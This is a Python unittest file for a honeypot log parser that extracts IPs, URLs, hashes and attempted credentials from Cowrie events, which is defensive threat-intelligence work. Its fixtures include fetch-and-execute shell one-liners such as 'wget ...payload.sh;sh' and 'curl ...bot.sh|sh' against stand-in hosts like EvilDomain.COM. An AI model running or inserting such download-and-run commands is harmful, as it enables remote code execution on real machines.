import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "src"))

from miel.extraction import extract_event, extract_events


class ExtractionTests(unittest.TestCase):
    def test_extracts_ip_command_credentials_url_and_hash(self):
        event = {
            "uuid": "event-1",
            "eventid": "cowrie.command.input",
            "session": "session-1",
            "src_ip": "203.0.113.10",
            "dst_ip": "192.0.2.1",
            "username": "root",
            "password": "secret",
            "input": "wget https://Example.com/payload",
            "message": "sha256=" + "A" * 64,
            "timestamp": "2026-11-05T10:00:00Z",
        }

        result = extract_event(event)

        self.assertEqual(len(result["event"]["event_uid"]), 64)
        self.assertEqual(result["event"]["event_uid"], extract_event(event)["event"]["event_uid"])
        event_different_time = dict(event, timestamp="2026-11-05T10:00:01Z")
        self.assertNotEqual(result["event"]["event_uid"], extract_event(event_different_time)["event"]["event_uid"])
        self.assertEqual(
            {(item["type"], item["normalized_value"]) for item in result["observables"]},
            {
                ("ip", "203.0.113.10"),
                ("url", "https://example.com/payload"),
                ("sha256", "A" * 64),
            },
        )
        self.assertEqual(
            result["artifacts"],
            [
                {"type": "username", "value": "root"},
                {"type": "password_attempt", "value": "secret"},
                {"type": "command", "value": "wget https://Example.com/payload"},
            ],
        )

    def test_extract_events_deduplicates_stable_event_ids(self):
        event = {"uuid": "same-sensor-uuid", "eventid": "cowrie.login.failed", "timestamp": "2026-11-05T10:00:00Z"}

        self.assertEqual(len(extract_events([event, event])), 1)

    def test_extract_url_stops_at_shell_separators(self):
        cases = [
            ("wget http://example.com/payload.sh;sh", "http://example.com/payload.sh"),
            ("curl -s http://example.com/malware;bash malware", "http://example.com/malware"),
            ("curl http://example.com/bot.sh|sh", "http://example.com/bot.sh"),
            ("(wget http://example.com/test.sh)", "http://example.com/test.sh"),
            ("wget http://example.com/run.sh&", "http://example.com/run.sh"),
        ]
        for cmd, expected_url in cases:
            event = {
                "eventid": "cowrie.command.input",
                "input": cmd,
                "timestamp": "2026-11-05T10:00:00Z",
            }
            res = extract_event(event)
            urls = [obs["normalized_value"] for obs in res["observables"] if obs["type"] == "url"]
            self.assertEqual(urls, [expected_url], f"Failed for command: {cmd}")

    def test_extract_url_preserves_path_and_query_case(self):
        event = {
            "eventid": "cowrie.command.input",
            "input": "wget HTTPS://EvilDomain.COM:8080/Dropper/Payload_V2.SH?Token=SecretKey_123#Tag",
            "timestamp": "2026-11-05T10:00:00Z",
        }
        res = extract_event(event)
        url_obs = next(obs for obs in res["observables"] if obs["type"] == "url")
        self.assertEqual(
            url_obs["value"],
            "HTTPS://EvilDomain.COM:8080/Dropper/Payload_V2.SH?Token=SecretKey_123#Tag",
        )
        self.assertEqual(
            url_obs["normalized_value"],
            "https://evildomain.com:8080/Dropper/Payload_V2.SH?Token=SecretKey_123#Tag",
        )

if __name__ == "__main__":
    unittest.main()
